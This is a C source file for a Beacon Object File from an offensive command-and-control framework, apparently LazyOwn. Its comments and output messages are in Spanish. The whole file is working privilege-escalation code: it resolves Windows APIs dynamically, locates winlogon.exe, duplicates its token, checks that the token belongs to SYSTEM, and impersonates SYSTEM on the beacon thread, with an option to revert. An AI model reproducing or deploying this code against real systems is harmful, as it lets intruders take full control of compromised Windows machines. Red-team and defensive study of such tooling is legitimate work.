/*
 * This file is part of Black Basalt Beacon / LazyOwn.
 * SPDX-License-Identifier: LicenseRef-AGPL-NOAI-1.0
 *
 * Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
 *
 * Licensed under the AGPLv3 plus the NOAI terms of the
 * AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI
 * License (AGPL-NOAI-1.0). See the LICENSE file in this
 * repository for the complete terms.
 *
 * sudo.c - escalate to SYSTEM by impersonating the winlogon.exe token.
 * Usage: no args / "sudo"  -> impersonate SYSTEM on the beacon thread.
 *        "revert"          -> call RevertToSelf to drop the impersonation.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// Símbolos garantizados en g_symbol_table
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;
extern PVOID __imp_CloseHandle;
extern PVOID __imp_FreeLibrary;
extern PVOID __imp_ImpersonateLoggedOnUser;
extern PVOID __imp_RevertToSelf;

#define TH32CS_SNAPPROCESS 0x00000002

typedef struct tagPROCESSENTRY32 {
    DWORD dwSize;
    DWORD cntUsage;
    DWORD th32ProcessID;
    ULONG_PTR th32DefaultHeapID;
    DWORD th32ModuleID;
    DWORD cntThreads;
    DWORD th32ParentProcessID;
    LONG pcPriClassBase;
    DWORD dwFlags;
    CHAR szExeFile[MAX_PATH];
} PROCESSENTRY32, *LPPROCESSENTRY32;

static int my_stricmp(const char* s1, const char* s2) {
    char c1, c2;
    while (*s1 && *s2) {
        c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
        c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
        if (c1 != c2) break;
        s1++; s2++;
    }
    c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
    c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
    return (int)c1 - (int)c2;
}

static int args_request_revert(const char* args, int alen) {
    int i = 0;
    if (!args || alen <= 0) return 0;
    while (i < alen && (args[i] == ' ' || args[i] == '\t' || args[i] == ',')) i++;
    const char* word = "revert";
    int w = 0;
    while (w < 6 && i < alen && args[i]) {
        char a = args[i], b = word[w];
        if (a >= 'A' && a <= 'Z') a = (char)(a + 32);
        if (a != b) return 0;
        i++; w++;
    }
    if (w != 6) return 0;
    if (i >= alen || !args[i]) return 1;
    return (args[i] == ' ' || args[i] == '\t' || args[i] == ',' || args[i] == '\0');
}

void go(char *args, int alen) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    BOOL (WINAPI *pCloseHandle)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_CloseHandle;
    BOOL (WINAPI *pFreeLibrary)(HMODULE) = (BOOL(WINAPI*)(HMODULE))__imp_FreeLibrary;
    BOOL (WINAPI *pImpersonateLoggedOnUser)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_ImpersonateLoggedOnUser;
    BOOL (WINAPI *pRevertToSelf)(void) = (BOOL(WINAPI*)(void))__imp_RevertToSelf;

    if (!pLoadLibraryA || !pGetProcAddress || !pCloseHandle || !pFreeLibrary) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] APIs críticas no disponibles\n");
        return;
    }

    if (args_request_revert(args, alen)) {
        if (!pRevertToSelf) {
            BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] RevertToSelf no disponible\n");
            return;
        }
        if (pRevertToSelf()) {
            BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] Impersonación revertida (RevertToSelf)\n");
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] RevertToSelf falló\n");
        }
        return;
    }

    if (!pImpersonateLoggedOnUser) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] ImpersonateLoggedOnUser no disponible\n");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\n");

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se pudo cargar advapi32.dll\n");
        return;
    }

    // Resolver APIs necesarias desde advapi32.dll
    typedef BOOL (WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
    typedef BOOL (WINAPI *pDuplicateTokenEx_t)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
    typedef BOOL (WINAPI *pGetTokenInformation_t)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    typedef DWORD* (WINAPI *pGetSidSubAuthority_t)(PSID, DWORD);

    pOpenProcessToken_t pOpenProcessToken = (pOpenProcessToken_t)pGetProcAddress(hAdvapi32, "OpenProcessToken");
    pDuplicateTokenEx_t pDuplicateTokenEx = (pDuplicateTokenEx_t)pGetProcAddress(hAdvapi32, "DuplicateTokenEx");
    pGetTokenInformation_t pGetTokenInformation = (pGetTokenInformation_t)pGetProcAddress(hAdvapi32, "GetTokenInformation");
    pGetSidSubAuthorityCount_t pGetSidSubAuthorityCount = (pGetSidSubAuthorityCount_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthorityCount");
    pGetSidSubAuthority_t pGetSidSubAuthority = (pGetSidSubAuthority_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthority");

    if (!pOpenProcessToken || !pDuplicateTokenEx || !pGetTokenInformation || !pGetSidSubAuthorityCount || !pGetSidSubAuthority) {
        pFreeLibrary(hAdvapi32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Falta una o más APIs de advapi32.dll\n");
        return;
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        pFreeLibrary(hAdvapi32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se pudo cargar kernel32.dll\n");
        return;
    }

    typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    typedef BOOL (WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI *pProcess32Next_t)(HANDLE, LPPROCESSENTRY32);
    typedef HANDLE (WINAPI *pOpenProcess_t)(DWORD, BOOL, DWORD);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pCreateToolhelp32Snapshot_t pCreateToolhelp32Snapshot = (pCreateToolhelp32Snapshot_t)pGetProcAddress(hKernel32, "CreateToolhelp32Snapshot");
    pProcess32First_t pProcess32First = (pProcess32First_t)pGetProcAddress(hKernel32, "Process32First");
    pProcess32Next_t pProcess32Next = (pProcess32Next_t)pGetProcAddress(hKernel32, "Process32Next");
    pOpenProcess_t pOpenProcess = (pOpenProcess_t)pGetProcAddress(hKernel32, "OpenProcess");
    pVirtualAlloc_t pVirtualAlloc = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pCreateToolhelp32Snapshot || !pProcess32First || !pProcess32Next || !pOpenProcess || !pVirtualAlloc || !pVirtualFree) {
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Falta una o más APIs de kernel32.dll\n");
        return;
    }

    // Buscar winlogon.exe
    DWORD winlogon_pid = 0;
    HANDLE hSnap = pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] CreateToolhelp32Snapshot falló\n");
        return;
    }

    PROCESSENTRY32 pe32 = {0};
    pe32.dwSize = sizeof(PROCESSENTRY32);
    if (pProcess32First(hSnap, &pe32)) {
        do {
            if (pe32.th32ProcessID <= 4) continue;
            if (my_stricmp(pe32.szExeFile, "winlogon.exe") == 0) {
                winlogon_pid = pe32.th32ProcessID;
                break;
            }
        } while (pProcess32Next(hSnap, &pe32));
    }
    pCloseHandle(hSnap);

    if (winlogon_pid == 0) {
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se encontró winlogon.exe\n");
        return;
    }

    // Abrir winlogon.exe para obtener token
    HANDLE hProcess = pOpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogon_pid);
    if (!hProcess) {
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] OpenProcess falló\n");
        return;
    }

    HANDLE hToken = NULL;
    if (!pOpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken)) {
        pCloseHandle(hProcess);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] OpenProcessToken falló\n");
        return;
    }
    pCloseHandle(hProcess);

    HANDLE hPrimaryToken = NULL;
    if (!pDuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hPrimaryToken)) {
        pCloseHandle(hToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] DuplicateTokenEx falló\n");
        return;
    }
    pCloseHandle(hToken);

    // Validar que el token es de SYSTEM (RID = 18)
    DWORD dwSize = 0;
    pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);
    if (dwSize == 0) {
        pCloseHandle(hPrimaryToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] GetTokenInformation tamaño 0\n");
        return;
    }

    void* pBuf = pVirtualAlloc(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pBuf) {
        pCloseHandle(hPrimaryToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] VirtualAlloc para token falló\n");
        return;
    }

    if (!pGetTokenInformation(hPrimaryToken, TokenUser, pBuf, dwSize, &dwSize)) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] GetTokenInformation falló\n");
        return;
    }

    TOKEN_USER* pTokenUser = (TOKEN_USER*)pBuf;
    PSID pSid = pTokenUser->User.Sid;
    PUCHAR pCount = pGetSidSubAuthorityCount(pSid);
    if (!pCount || *pCount < 1) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] SID inválido\n");
        return;
    }

    DWORD* pRid = pGetSidSubAuthority(pSid, *pCount - 1);
    BOOL isSystem = (pRid && *pRid == 18);
    pVirtualFree(pBuf, 0, MEM_RELEASE);

    if (!isSystem) {
        pCloseHandle(hPrimaryToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Token NO es de SYSTEM (RID != 18)\n");
        return;
    }

    // === IMPERSONACIÓN: el núcleo del BOF ===
    if (!pImpersonateLoggedOnUser(hPrimaryToken)) {
        pCloseHandle(hPrimaryToken);
        pFreeLibrary(hAdvapi32);
        pFreeLibrary(hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] ImpersonateLoggedOnUser falló\n");
        return;
    }

    // ImpersonateLoggedOnUser duplica el token; podemos cerrar el original.
    pCloseHandle(hPrimaryToken);
    pFreeLibrary(hAdvapi32);
    pFreeLibrary(hKernel32);

    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] ¡Impersonación como SYSTEM activa en el hilo actual!\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] Usa 'sudo revert' para volver a la identidad del beacon.\n");
}
